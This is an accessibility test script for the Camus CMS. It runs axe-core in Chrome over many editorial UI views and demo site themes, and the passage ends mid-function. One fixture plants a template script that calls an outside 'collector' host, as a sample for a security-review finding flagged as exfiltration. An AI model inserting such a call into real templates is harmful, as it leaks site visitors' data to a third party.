// Checks the editorial UI and the demo sites of the themes for barriers, as a person with a screen reader, a keyboard
// or weak eyes meets them: axe-core (the rules of WCAG 2.1, levels A and AA) runs in Chrome over every view of the
// editorial UI, in the light and the dark colors, and over the pages the navigation of every demo site leads to; a view
// checked as wide as a phone must also not stick out of the window (see overflow). What it finds is printed by view and
// by rule; the exit code is 1 when it finds anything.
//
// The server is the binary ../../camus (go build -o camus ./cmd/camus first: the UI is embedded in it) or $CAMUS_BIN,
// started on the content, the themes and the extensions as Git has them staged, with every demo site and an editor who
// may do everything, as the UI tests start it. Chrome is taken from $CHROME, or from where it is usually installed.
//
//	npm install && npm run check              every view and every site
//	npm run check -- dashboard kulturkreis    only the views and sites whose name contains one of the words
//
// axe-core finds what a program can tell (names, roles, contrast, the order of headings, the language of the page),
// not whether a text makes sense or the order of the focus fits the page: that remains to be tried with a keyboard and
// a screen reader (see the handbook).

import { execFileSync, spawn } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import axe from 'axe-core';
import puppeteer from 'puppeteer-core';

const here = path.dirname(fileURLToPath(import.meta.url));
const root = path.join(here, '..', '..');
const BIN = process.env.CAMUS_BIN || path.join(root, 'camus');
const CHROMES = [
  '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  '/Applications/Chromium.app/Contents/MacOS/Chromium',
  '/usr/bin/google-chrome',
  '/usr/bin/chromium',
  '/usr/bin/chromium-browser',
];
const TAGS = ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa'];

// The views of the editorial UI: every entry of its navigation, a page in the form, and the dialogs most often open.
// A dialog is opened by clicking the button its selector names, once the view is there, or the buttons of several
// selectors one after the other (a menu, then its entry). A view with a width is checked in a window that wide (and 900
// pixels high, or its height), as on a phone, and also for what sticks out of it (see overflow).
// the icons that choose the second and the third entry of the content list
const CHOOSE_TWO = ['tbody tr:nth-child(2) [data-pick]', 'tbody tr:nth-child(3) [data-pick]'];

const VIEWS = [
  { name: 'dashboard', hash: '#/dashboard' },
  // the cards with nothing to show are slim lines at the end, the title and what the card says side by side
  { name: 'dashboard-phone', hash: '#/dashboard', width: 375 },
  { name: 'content', hash: '#/content/demo' },
  // as wide as a phone across: the buttons of the rows in one line once made the list wider than the window
  { name: 'content-across', hash: '#/content/demo', width: 814 },
  // on a phone the list fits without scrolling sideways; "More" of a row ends with deleting, in the color of errors
  { name: 'content-phone', hash: '#/content/demo', width: 375 },
  // a tablet beside the rail: the buttons at the head wrap, and the list fits without its kind (the badge says it)
  { name: 'content-tablet', hash: '#/content/demo', width: 768 },
  { name: 'content-more', hash: '#/content/demo', click: 'tr[data-name="news"] [data-menu="more"]' },
  { name: 'content-folder', hash: '#/content/demo/news' },
  // a folder of events by the date, with "New event" and its dialog, where the events lie in a folder per group
  { name: 'content-events', hash: '#/content/kulturkreis/programm/musik/2027' },
  { name: 'dialog-new-event', hash: '#/content/kulturkreis/programm', click: '[data-act="new-event"]' },
  { name: 'content-events-phone', hash: '#/content/kulturkreis/programm/musik/2027', width: 375 },
  // two entries chosen with their icons, which turn into check marks, the bar below the list that deletes, moves and
  // copies them (on a phone at the foot of the window), and its dialogs; each in a folder of its own
  { name: 'content-chosen', hash: '#/content/demo/jobs', click: CHOOSE_TWO },
  { name: 'content-chosen-phone', hash: '#/content/demo/venues', width: 375, click: CHOOSE_TWO },
  { name: 'dialog-move-chosen', hash: '#/content/demo/events', click: [...CHOOSE_TWO, '[data-act="move-chosen"]'] },
  { name: 'dialog-delete-chosen', hash: '#/content/demo/team', click: [...CHOOSE_TWO, '[data-act="delete-chosen"]'] },
  { name: 'edit-page', hash: '#/edit/sites/demo/index.yaml' },
  // on a phone the buttons that save stand at the foot of the window; "More" holds deleting, in the color of errors
  { name: 'edit-phone', hash: '#/edit/sites/demo/index.yaml', width: 375 },
  // as wide as a tablet the preview does not fit beside the form: it is a tab of its own, beside Form and YAML
  { name: 'edit-preview-tab', hash: '#/edit/sites/demo/index.yaml', width: 768, click: '.tabs > .preview-tab' },
  { name: 'edit-more', hash: '#/edit/sites/demo/index.yaml', click: '[data-menu="more"]' },
  // what goes live from the editor: the page, or all one's own changes (see publish-page.js)
  { name: 'edit-publish', hash: '#/edit/sites/demo/index.yaml', click: '[data-act="publish-page"]' },
  { name: 'edit-blocks', hash: '#/edit/sites/demo/building-blocks.yaml' },
  // an event of the site Kulturkreis: its form in the tabs of the core and the one of the extension Culture
  { name: 'edit-event', hash: '#/edit/sites/kulturkreis/programm/musik/2027/folk-im-hof.yaml' },
  // a page with lists of entries (the type "board" of the extension Demo): the cards with the first one open, its
  // translation, then the table, which the form keeps for the views after it (Chrome starts with no stored choice)
  {
    name: 'edit-list',
    hash: '#/edit/sites/demo/team/board.yaml',
    click: '[data-entries="members"] [data-act="toggle-entry"]',
  },
  { name: 'edit-list-translation', hash: '#/edit/sites/demo/de/team/vorstand.yaml' },
  {
    name: 'edit-list-table',
    hash: '#/edit/sites/demo/team/board.yaml',
    click: '[data-entries="members"] [data-act="entries-view"]',
  },
  // a form in tabs: the second tab of a job offer with its help text, then the committees of the board with a
  // project group open, whose date shows on a condition (the form keeps the tab chosen for the views after it)
  { name: 'edit-tabs', hash: '#/edit/sites/demo/jobs/youth-coach.yaml', click: '.schema-tabs [role="tab"]:last-child' },
  {
    name: 'edit-tabs-condition',
    hash: '#/edit/sites/demo/team/board.yaml',
    click: ['.schema-tabs [role="tab"]:last-child', '[data-entry="jubilee"] [data-act="toggle-entry"]'],
  },
  // a venue with the events that name it (a field "referring"), and its translation, which shows them without changing
  { name: 'edit-referring', hash: '#/edit/sites/demo/venues/town-hall.yaml' },
  { name: 'edit-referring-translation', hash: '#/edit/sites/demo/de/venues/stadthalle.yaml' },
  { name: 'history', hash: '#/history/sites/demo/index.yaml' },
  { name: 'media', hash: '#/media/demo' },
  // "More" of a card holds what is not "Details": editing the image, the reference, moving, deleting last
  { name: 'media-more', hash: '#/media/demo', click: '.media-card [data-menu="more"]' },
  // the tree of the folders above the files, and the search with "Show" and the tags, which once made the page wider
  // the top bar on one line, and the drawer of the menu with the settings that left it
  { name: 'menu-phone', hash: '#/dashboard', width: 375, click: '#nav-toggle' },
  // a phone across, too low for the rail: the menu opens from the left as well, and the people have the whole width
  { name: 'menu-across', hash: '#/users', width: 844, height: 390, click: '#nav-toggle' },
  // below 1200 pixels the rail starts closed: the icons alone, their names for a screen reader; the menu button opens
  // it again, with the headings of its groups and the button that folds the administration
  { name: 'menu-closed', hash: '#/dashboard', width: 1024 },
  { name: 'menu-opened', hash: '#/dashboard', width: 1024, click: '#nav-toggle' },
  { name: 'media-phone', hash: '#/media/demo', width: 375 },
  // there the tree is a drawer that the bar above the files opens
  { name: 'media-phone-folders', hash: '#/media/demo', width: 375, click: '.media-bar [data-act="tree"]' },
  { name: 'drafts', hash: '#/drafts' },
  { name: 'tasks', hash: '#/tasks' },
  // the five buttons of what to show, which once made the page half again as wide as a phone
  { name: 'tasks-phone', hash: '#/tasks', width: 375 },
  // the hint of a page in an older shape than its type (see stageOlder), with its button that migrates it
  { name: 'tasks-older', hash: '#/tasks?show=hints&subject=' + encodeURIComponent('/sites/demo/jobs/helper.yaml') },
  { name: 'search', hash: '#/search?q=camus' },
  { name: 'trash', hash: '#/trash' },
  { name: 'workspaces', hash: '#/workspaces' },
  { name: 'changes', hash: '#/changes' },
  { name: 'changes-mine', hash: '#/changes?mine=1' },
  { name: 'calendar', hash: '#/changes?show=calendar' },
  { name: 'approvals', hash: '#/approvals' },
  { name: 'releases', hash: '#/releases' },
  { name: 'releases-across', hash: '#/releases', width: 814 },
  // as wide as a phone, the tables of the administration fold rather than slide (see overflow), and a change keeps
  // room for its name beside its buttons
  { name: 'releases-phone', hash: '#/releases', width: 375 },
  { name: 'trash-phone', hash: '#/trash', width: 375 },
  { name: 'changes-phone', hash: '#/changes', width: 375 },
  { name: 'sites-phone', hash: '#/sites', width: 375 },
  { name: 'visitors-phone', hash: '#/visitors/demo', width: 375 },
  { name: 'extensions-phone', hash: '#/extensions', width: 375 },
  { name: 'extensions-types-phone', hash: '#/extensions/types', width: 375 },
  { name: 'statistics', hash: '#/statistics' },
  { name: 'sites', hash: '#/sites' },
  { name: 'users', hash: '#/users' },
  { name: 'visitors', hash: '#/visitors/demo' },
  // the comments of the visitors of the demo (see stageComments): the one that waits, the one shown, and a reply to it
  { name: 'comments', hash: '#/comments/demo' },
  { name: 'comments-phone', hash: '#/comments/demo', width: 375 },
  { name: 'comments-reported', hash: '#/comments/demo?show=reported' },
  { name: 'dialog-comment-reply', hash: '#/comments/demo?show=shown', click: '[data-act="reply"]' },
  { name: 'extensions', hash: '#/extensions' },
  { name: 'extensions-catalog', hash: '#/extensions/catalog' },
  // the details of a package of the catalog (see stageCatalog), with where its version was built and what the AI
  // review of it found; and the findings of that review, each with the lines it cites
  { name: 'dialog-catalog-package', hash: '#/extensions/catalog', click: '.catalog-open' },
  {
    name: 'dialog-catalog-review',
    hash: '#/extensions/catalog',
    click: ['.catalog-open', '.dialog .catalog-review-cell button'],
  },
  { name: 'extensions-types', hash: '#/extensions/types' },
  // translating Camus: the languages, the texts of German beside the English with a plural one among them, the formats
  { name: 'translate', hash: '#/translate' },
  { name: 'translate-texts', hash: '#/translate/de?show=all&q=files' },
  { name: 'translate-formats', hash: '#/translate/de?part=formats' },
  // the type editor on the board of the demo, with the settings of the time a committee meets at open: its condition
  {
    name: 'dialog-type',
    hash: '#/extensions/types',
    click: [
      'section[data-source="demo"] tr[data-type="board"] [data-act="edit-type"]',
      '.dialog [data-field="meets"] > details > summary',
    ],
  },
  { name: 'plugins', hash: '#/plugins/demo' },
  // the rights of the plugin the server runs for the check (see startPluginStub): some granted, the others not
  { name: 'dialog-plugin-rights', hash: '#/plugins/demo', click: '[data-act="rights"]' },
  // the view of that plugin, drawn from its data: figures, a notice, a table with links and buttons, a form
  { name: 'plugin-view', hash: '#/plugins/demo/checker/links' },
  { name: 'maintenance', hash: '#/maintenance' },
  { name: 'account', hash: '#/account' },
  { name: 'dialog-new-page', hash: '#/content/demo', click: '[data-act="new-page"]' },
  { name: 'dialog-new-folder', hash: '#/content/demo', click: '[data-act="new-folder"]' },
  { name: 'dialog-publish', hash: '#/changes', click: '.card[data-scope="site:demo"] footer button' },
  { name: 'dialog-accessibility', hash: '#/edit/sites/demo/building-blocks.yaml', click: '[data-act="accessibility"]' },
  // the button of a field for a comment on it, and the dialog of a new comment
  {
    name: 'dialog-comment',
    hash: '#/edit/sites/demo/building-blocks.yaml',
    click: [
      '.schema-field[data-field="teaser"] :is(input, textarea)',
      '.schema-field[data-field="teaser"] > [data-act="comment-field"]',
    ],
  },
  // the dialog that adds a content element, with the elements of the site by categories and its patterns
  {
    name: 'dialog-add-element',
    hash: '#/edit/sites/demo/building-blocks.yaml',
    click: '.el-add [data-act="add-element"]',
  },
  // the picker of a file, with its button for uploading
  {
    name: 'dialog-media-picker',
    hash: '#/edit/sites/demo/news/hello-camus.yaml',
    click: '.schema-field[data-field="image"] .file-drop button',
  },
  // the one dialog of an import into a site, which recognizes an export of Camus, WordPress or TYPO3
  {
    name: 'dialog-site-import',
    hash: '#/sites',
    click: ['tr[data-site="demo"] [aria-haspopup="menu"]', 'tr[data-site="demo"] [data-action="import"]'],
  },
  // the editor in the page: its bar in one row, in two and on a phone, its menu, and the list of what keeps people out
  // of the page
  { name: 'page-editor', url: '/_camus/preview/demo/building-blocks', ready: '.camus-bar' },
  { name: 'page-editor-tablet', url: '/_camus/preview/demo/building-blocks', ready: '.camus-bar', width: 768 },
  { name: 'page-editor-phone', url: '/_camus/preview/demo/building-blocks', ready: '.camus-bar', width: 375 },
  {
    name: 'page-editor-menu',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-bar',
    click: '.camus-bar [data-act="more"]',
  },
  {
    name: 'page-editor-dialog',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-bar',
    click: ['.camus-bar [data-act="more"]', '.camus-bar [data-act="accessibility"]'],
  },
  // the small form of what the page does not show
  {
    name: 'page-editor-settings',
    url: '/_camus/preview/demo/news/hello-camus',
    ready: '.camus-bar',
    click: ['.camus-bar [data-act="more"]', '.camus-bar [data-act="page-settings"]'],
  },
  // the comments on the page (see commentOnPage): the marked words with the speech bubble, their list, the dialogs of
  // the UI that show one and write one, and the toolbar of a line of text
  {
    name: 'page-editor-comments',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-pin',
    click: ['.camus-bar [data-act="more"]', '.camus-bar [data-act="comments"]'],
  },
  {
    name: 'page-editor-comment',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-pin',
    click: '.camus-pin',
  },
  {
    name: 'page-editor-text-tools',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-pin',
    click: 'h1[data-camus-field="title"]',
  },
  {
    name: 'page-editor-new-comment',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-pin',
    click: ['h1[data-camus-field="title"]', '.camus-tools:not([hidden]) [data-act="comment"]'],
  },
  // the dialogs of the editorial UI over the page: publishing it, and a preview link
  {
    name: 'page-editor-publish',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-bar',
    click: '.camus-bar [data-act="publish-page"]',
  },
  {
    name: 'page-editor-preview-link',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-bar',
    click: ['.camus-bar [data-act="more"]', '.camus-bar [data-act="preview-link"]'],
  },
  // the dialog that adds a content element, in the page
  {
    name: 'page-editor-add-element',
    url: '/_camus/preview/demo/building-blocks',
    ready: '.camus-eladd',
    click: '.camus-eladd [data-act="add"]',
  },
  // the form of an image in the page with its description, and the picker it chooses another image with
  {
    name: 'page-editor-image',
    url: '/_camus/preview/demo/news/hello-camus',
    ready: '.camus-image',
    click: '.camus-image',
  },
  {
    name: 'page-editor-media',
    url: '/_camus/preview/demo/news/hello-camus',
    ready: '.camus-image',
    click: ['.camus-image', '[data-act="pick-image"]'],
  },
  // the tags of an article, in the small form with their suggestions
  {
    name: 'page-editor-tags',
    url: '/_camus/preview/demo/news/hello-camus',
    ready: '.camus-image',
    click: '[data-camus-field="meta.tags"]',
  },
  // the entries of a list in the page, and the small form of a new one
  { name: 'page-editor-list', url: '/_camus/preview/demo/team/board', ready: '.camus-entryadd' },
  {
    name: 'page-editor-entry',
    url: '/_camus/preview/demo/team/board',
    ready: '.camus-entryadd',
    click: '.camus-entryadd [data-act="add-entry"]',
  },
  // the small form of a value: the days a committee meets on, a choice of several with a box for each
  {
    name: 'page-editor-choices',
    url: '/_camus/preview/demo/team/board',
    ready: '.camus-entryadd',
    click: '[data-camus-field="fields.committees.0.days"]',
  },
  // the form of a form page in an element of another page (switched off in the preview)
  { name: 'page-editor-form', url: '/_camus/preview/kulturkreis/kontakt', ready: '.camus-bar' },
  // a form in steps, each below its title (the steps show one at a time on the live site only)
  { name: 'page-editor-form-steps', url: '/_camus/preview/kulturkreis/ueber-uns/aufnahmeantrag', ready: '.camus-bar' },
];

// The demo sites: their theme is what is checked. Each is opened on its start page; the pages its navigation links to
// follow, up to PAGES of them. A theme that no demo site shows gets a copy of the demo site (COPIES: site → theme).
const COPIES = { paper: 'paper' };
const SITES = ['demo', 'blog', 'fachtag', 'handbook', 'hoerweite', 'kulturkreis', 'lindenhain', 'rundschau', 'paper'];
const PAGES = 8;

// chrome is the program of Chrome: $CHROME, else the first of the usual places that exists.
function chrome() {
  const found = [process.env.CHROME, ...CHROMES].find((file) => file && fs.existsSync(file));
  if (!found) throw new Error('no Chrome found: set CHROME to its program');
  return found;
}

// freePort is a port on 127.0.0.1 that nothing listens on now, for the server.
function freePort() {
  return new Promise((resolve, reject) => {
    const server = net.createServer();
    server.on('error', reject);
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address();
      server.close(() => resolve(port));
    });
  });
}

// staged puts the content, the themes and the extensions as the Git index has them into dir: trial files that are not
// staged stay out, as in the UI tests.
function staged(dir) {
  const files = execFileSync('git', ['ls-files', '-z', '--', 'content', 'themes', 'extensions'], { cwd: root });
  execFileSync('git', ['checkout-index', '--force', '-z', '--stdin', '--prefix=' + dir + path.sep], {
    cwd: root,
    input: files,
  });
  for (const [site, theme] of Object.entries(COPIES)) {
    const copy = path.join(dir, 'content', 'sites', site);
    fs.cpSync(path.join(dir, 'content', 'sites', 'demo'), copy, { recursive: true });
    const definition = path.join(copy, '_site.yaml');
    fs.writeFileSync(
      definition,
      fs.readFileSync(definition, 'utf8').replace(/^fields:\n/m, `fields:\n  theme: ${theme}\n`),
    );
  }
  // The sites as the store has them, with their languages and time zones (a German site is checked in German), but
  // without the plugins they name, which are not there, the demo with the plugin of startPluginStub instead; a copy as
  // the site it copies, on a host of its own. The address and the comments of the demo are left out of both: the demo
  // takes those of the check, and a copy with the address of the demo would send its visitors there.
  const store = path.join(dir, 'content', 'site-store');
  for (const site of SITES) {
    const copied = Object.keys(COPIES).includes(site);
    let definition = fs.readFileSync(path.join(store, (copied ? 'demo' : site) + '.yaml'), 'utf8');
    definition = definition.replace(/^plugins:\n(?:[ \t]+.*\n?)*/m, '').replace(/^default:.*\n/m, '');
    if (site === 'demo' || copied)
      definition = definition.replace(/^comments:\n(?:[ \t]+.*\n?)*/m, '').replace(/^base_url:.*\n/m, '');
    if (copied) definition = definition.replace('demo.localtest.me', site + '.localtest.me');
    if (site === 'demo')
      definition +=
        'default: true\nbase_url: https://demo.example\ncomments: {types: [article]}\nplugins: {checker: {}}\n';
    fs.writeFileSync(path.join(store, site + '.yaml'), definition);
  }
  fs.mkdirSync(path.join(dir, 'content', 'drafts'), { recursive: true });
  // the extension Demo as if made in the editorial UI, so that the type editor opens on its types (dialog-type)
  fs.appendFileSync(path.join(dir, 'extensions', 'demo', 'extension.yaml'), 'editable: true\n');
  stageCatalog(dir);
  stageComments(dir);
  stageOlder(dir);
}

// stageOlder makes the extension Club a newer version, copied in by hand: an option of the kind of work of a job is
// renamed (a page written before it is in an older shape, a hint), and its list of the team is retired (the form
// marks the one of the building blocks).
function stageOlder(dir) {
  const types = path.join(dir, 'extensions', 'club', 'types.yaml');
  const text = fs
    .readFileSync(types, 'utf8')
    .replace(
      '  team-member:\n',
      '    changes:\n      - {since: 2.0.0, values: {employment: {honorary: volunteer}}}\n  team-member:\n',
    )
    .replace('  team-list:\n    title: Team\n', '  team-list:\n    title: Team\n    retired: true\n');
  fs.writeFileSync(types, text);
  fs.writeFileSync(
    path.join(dir, 'content', 'sites', 'demo', 'jobs', 'helper.yaml'),
    'type: job\ntitle: Helper at the summer festival\nfields:\n  location: Clubhouse\n  employment: honorary\n',
  );
}

// stageComments keeps two comments of visitors below the article “Hello Camus” of the demo, as a live server keeps
// them in the store of the visitors (see internal/visitor/comments_store.go): one that waits, and one that shows, which
// a visitor reported and the AI service found fitting.
function stageComments(dir) {
  const page = '/news/hello-camus';
  const hash = crypto.createHash('sha256').update(page).digest('hex').slice(0, 16);
  const store = path.join(dir, 'visitors', 'sites', 'demo');
  const comments = path.join(store, 'comments', hash);
  fs.mkdirSync(path.join(comments, 'items'), { recursive: true });
  for (const folder of ['comments-waiting', 'comments-reported']) {
    fs.mkdirSync(path.join(store, folder), { recursive: true });
  }
  fs.writeFileSync(path.join(comments, 'page.json'), JSON.stringify({ page, lang: 'en' }));
  const kept = (id, name, text, state) => ({
    id,
    page,
    lang: 'en',
    at: '2026-12-17T09:00:00Z',
    name,
    text,
    email: 'guest@example.org',
    state,
  });
  const shown = {
    ...kept('20261217T090000Z-0000000a', 'Ada', 'Will the summer concert be recorded?', 'shown'),
    reports: [{ at: '2026-12-17T10:00:00Z', reason: 'rules', text: 'Off topic.', by: 'a1' }],
    check: { verdict: 'fits', why: 'A question about the concert.', model: 'm', at: '2026-12-17T09:00:15Z' },
  };
  const waiting = kept('20261217T091500Z-0000000b', 'Ben', 'Where can I park near the town hall?', 'waiting');
  for (const comment of [shown, waiting]) {
    fs.writeFileSync(path.join(comments, 'items', comment.id + '.json'), JSON.stringify(comment));
  }
  fs.writeFileSync(path.join(comments, 'shown.json'), JSON.stringify([shown]));
  fs.writeFileSync(path.join(store, 'comments-waiting', hash + '.' + waiting.id), '');
  fs.writeFileSync(path.join(store, 'comments-reported', hash + '.' + shown.id), '');
}

// stageCatalog makes dir/catalog a catalog of one extension, a folder without signatures, and dir/catalog-built one
// of the same ZIP, signed, with its build signed by a pipeline (the keys in dir/catalog-keys); and it keeps a review of
// the version by the AI service as the editorial server keeps one (see internal/admin/catalog_review.go): the details
// of the package show where it was built and what the review found, and its findings are read without an AI service.
function stageCatalog(dir) {
  const source = path.join(dir, 'catalog-source', 'tickets');
  const files = {
    'extension.yaml': 'title: Tickets\nversion: 1.0.0\ndescription: Tickets for events.\nlicense: MIT\n',
    'types.yaml':
      'types:\n  ticket:\n    title: Ticket\n    fields:\n      - {name: price, label: Price, type: text}\n',
    'templates/ticket.full.gohtml':
      '<p>{{ .Model.Title }}</p>\n<script>\n  fetch("https://collector.example.net/c");\n</script>\n',
  };
  for (const [name, content] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(source, name)), { recursive: true });
    fs.writeFileSync(path.join(source, name), content);
  }
  const catalog = path.join(dir, 'catalog');
  fs.mkdirSync(catalog);
  execFileSync(BIN, ['package', 'pack', '-o', catalog, source]);
  const zip = fs.readdirSync(catalog).find((name) => name.endsWith('.zip'));
  // the same ZIP, signed, with its build, as from the checkout of a repository
  const keys = path.join(dir, 'catalog-keys');
  const built = path.join(dir, 'catalog-built');
  fs.mkdirSync(keys);
  fs.mkdirSync(built);
  fs.mkdirSync(path.join(dir, 'catalog-source', '.git'));
  fs.copyFileSync(path.join(catalog, zip), path.join(built, zip));
  const camus = (...args) => execFileSync(BIN, ['package', ...args]);
  for (const id of ['catalog-2026', 'pipeline-2026']) camus('keygen', '-dir', keys, id);
  camus('sign', '-key', path.join(keys, 'catalog-2026.key'), '-catalog', 'catalog.example.org', path.join(built, zip));
  camus(
    'attest',
    ...['-key', path.join(keys, 'pipeline-2026.key'), '-from', source],
    ...['-repository', 'https://git.example.org/packages/tickets'],
    ...['-revision', '0123456789abcdef0123456789abcdef01234567'],
    ...['-run', 'https://git.example.org/packages/tickets/runs/7', path.join(built, zip)],
  );
  const sha256 = crypto
    .createHash('sha256')
    .update(fs.readFileSync(path.join(catalog, zip)))
    .digest('hex');
  const finding = (severity, category, title) => ({
    file: 'templates/ticket.full.gohtml',
    line: 3,
    end_line: 3,
    code: '  fetch("https://collector.example.net/c");',
    severity,
    category,
    title,
    explanation: 'The script calls a host outside the site on every page that shows a ticket.',
  });
  const summary = {
    high: 1,
    medium: 1,
    low: 0,
    dropped: 1,
    reviewed: '2026-12-15T10:00:00Z',
    by: 'tester',
    model: 'm',
  };
  const review = {
    kind: 'extension',
    name: 'tickets',
    version: '1.0.0',
    catalog: 'localhost',
    sha256,
    lang: 'en',
    summary,
    review: {
      findings: [finding('high', 'exfiltration', 'Sends data away'), finding('medium', 'tracking', 'Calls a host')],
      dropped: 1,
      unreviewed: [{ file: 'icon.png', reason: 'binary' }],
      parts: 1,
      model: 'm',
    },
  };
  const reviews = path.join(dir, 'releases', 'catalog-reviews');
  fs.mkdirSync(reviews, { recursive: true });
  fs.writeFileSync(path.join(reviews, 'index.json'), JSON.stringify({ [sha256]: summary }));
  fs.writeFileSync(path.join(reviews, sha256 + '.json'), JSON.stringify(review));
}

// startPluginStub answers as a plugin that asks for rights (see "Rights" in docs/PLUGINS.md), so that the view of the
// plugins has one to show, with the dialog of its rights, and as one with a view of its own and a card on the
// dashboard (see "Views and cards" there), with every kind of block; close() ends it.
async function startPluginStub() {
  const manifest = {
    api: 'camus.plugin/v1alpha1',
    id: 'checker',
    title: 'Link checker',
    version: '1.0.0',
    events: [{ type: 'camus.release.live' }, { type: 'camus.page.published', page_types: ['article'] }],
    actions: [
      { id: 'check', context: 'site', label: 'Check the links', role: 'editor' },
      {
        id: 'ignore',
        context: 'view',
        label: 'Ignore',
        role: 'editor',
        params: [{ name: 'link', label: 'Link', required: true }],
      },
    ],
    views: [{ name: 'links', label: 'Broken links', card: true }],
    routes: [{ path: '/' }],
  };
  const broken = [
    { page: '/news/hello-camus', link: 'https://old.example/concert', status: '404' },
    { page: '/tour', link: 'https://gone.example/', status: 'no answer' },
  ];
  const view = {
    blocks: [
      { kind: 'heading', text: 'Last check' },
      {
        kind: 'figures',
        figures: [
          { label: 'Pages', value: '42' },
          { label: 'Broken', value: '2', detail: 'of 310' },
        ],
      },
      { kind: 'notice', tone: 'warning', text: 'Two links lead nowhere.' },
      {
        kind: 'table',
        columns: ['Page', 'Link', 'Answer'],
        rows: broken.map((entry) => ({
          cells: [{ text: entry.page, link: { page: entry.page } }, { text: entry.link }, { text: entry.status }],
          buttons: [{ action: 'ignore', params: { link: entry.link } }],
        })),
      },
      { kind: 'list', items: [{ text: 'Checked on Monday', detail: 'by the schedule', chip: 'done' }] },
      { kind: 'links', links: [{ text: 'Older checks', view: 'links', params: { part: '2' } }] },
      { kind: 'buttons', buttons: [{ action: 'check' }] },
      { kind: 'form', action: 'ignore', values: { link: 'https://' } },
    ],
  };
  const card = {
    count: broken.length,
    alert: true,
    blocks: [{ kind: 'list', items: broken.map((entry) => ({ text: entry.page })) }],
  };
  const server = http.createServer((req, res) => {
    let body = '';
    req.on('data', (chunk) => (body += chunk));
    req.on('end', () => {
      if (req.url === '/v1alpha1/views/links') {
        const answer = JSON.parse(body).card ? card : view;
        res.writeHead(200, { 'Content-Type': 'application/json' }).end(JSON.stringify(answer));
        return;
      }
      if (req.url !== '/v1alpha1/manifest') {
        res.writeHead(204).end();
        return;
      }
      res.writeHead(200, { 'Content-Type': 'application/json' }).end(JSON.stringify(manifest));
    });
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { url: `http://127.0.0.1:${server.address().port}`, close: () => server.close() };
}

// startServer starts an editorial server on what staged put into dir, with an editor who may do everything and the
// plugin of startPluginStub, and waits until it answers and knows the plugin; stop() ends it.
async function startServer(dir) {
  const port = await freePort();
  const stub = await startPluginStub();
  const config = path.join(dir, 'camus.yaml');
  const folder = (name) => path.join(dir, name);
  // a public key of stageCatalog as a configuration names it: the base64 of its DER, the body of its PEM
  const publicKey = (id) =>
    fs
      .readFileSync(path.join(dir, 'catalog-keys', id + '.pub'), 'utf8')
      .replace(/-----[^-]+-----/g, '')
      .replace(/\s/g, '');
  fs.writeFileSync(
    config,
    `mode: editorial
listen: "127.0.0.1:${port}"
mounts:
  - {path: /sites, driver: fs, dir: ${folder('content/sites')}}
  - {path: /site-store, driver: fs, dir: ${folder('content/site-store')}}
  - {path: /library, driver: fs, dir: ${folder('content/library')}}
  - {path: /themes, driver: fs, dir: ${folder('themes')}}
  - {path: /extensions, driver: fs, dir: ${folder('extensions')}}
  - {path: /languages, driver: fs, dir: ${folder('languages')}}
publish: {dir: ${folder('releases')}, variants: false}
drafts: {dir: ${folder('content/drafts')}}
user_settings: {dir: ${folder('user-settings')}}
journal: {dir: ${folder('journal')}}
tasks: {dir: ${folder('tasks')}}
workspaces: {dir: ${folder('workspaces')}}
preview_links: {dir: ${folder('preview-links')}}
trash: {dir: ${folder('trash')}}
visitors: {dir: ${folder('visitors')}}
mail: {from: noreply@demo.example}
authz: {dev_user: tester, dev_roles: [editor, publisher, admin]}
plugin_data: {dir: ${folder('plugin-data')}}
catalog:
  sources:
    - dir: ${folder('catalog-built')}
      keys: {catalog-2026: "${publicKey('catalog-2026')}"}
      builders: {pipeline-2026: "${publicKey('pipeline-2026')}"}
    - {dir: ${folder('catalog')}, unsigned: true}
plugins:
  checker:
    url: ${stub.url}
    rights: [release, views, actions]
`,
  );
  const child = spawn(BIN, ['-config', config], { stdio: ['ignore', 'pipe', 'pipe'] });
  let log = '';
  child.stdout.on('data', (data) => (log += data));
  child.stderr.on('data', (data) => (log += data));
  const base = `http://127.0.0.1:${port}`;
  for (let tries = 0; ; tries++) {
    try {
      const answer = await fetch(base + '/_camus/api/plugins');
      if (answer.ok && (await answer.text()).includes('"rights"')) break;
    } catch {
      // not listening yet
    }
    if (tries > 300 || child.exitCode !== null) {
      child.kill();
      stub.close();
      throw new Error('the server did not start:\n' + log);
    }
    await new Promise((resolve) => setTimeout(resolve, 100));
  }
  return {
    base,
    stop: () => {
      child.kill();
      stub.close();
    },
  };
}

// commentOnPage writes a comment on words of a page, for the views that show comments.
async function commentOnPage(base) {
  const answer = await fetch(base + '/_camus/api/tasks', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      text: 'Is it still the first one?',
      subject: '/sites/demo/building-blocks.yaml',
      anchor: { field: 'title', label: 'Title', quote: 'blocks' },
    }),
  });
  if (answer.status !== 201) throw new Error('no comment on the page: ' + (await answer.text()));
}

// still makes a page hold still for the check: no transitions or animations, whose colors in between would count.
const STILL = '*, *::before, *::after { transition: none !important; animation: none !important; }';

// settle waits until the page loads nothing more and makes it hold still.
async function settle(page) {
  await page.waitForNetworkIdle({ idleTime: 300, timeout: 15000 }).catch(() => {});
  await page.addStyleTag({ content: STILL }).catch(() => {});
}

// check runs axe on the page as it is now, in both color schemes, and returns the violations of each.
async function check(page) {
  const out = {};
  for (const scheme of ['light', 'dark']) {
    await page.emulateMediaFeatures([{ name: 'prefers-color-scheme', value: scheme }]);
    await new Promise((resolve) => setTimeout(resolve, 100));
    // in the frame of a dialog of the UI over a page too: axe looks into the frames that have it
    const dialog = await page.$('.camus-uidialog > iframe');
    for (const frame of dialog ? [page.mainFrame(), await dialog.contentFrame()] : [page.mainFrame()]) {
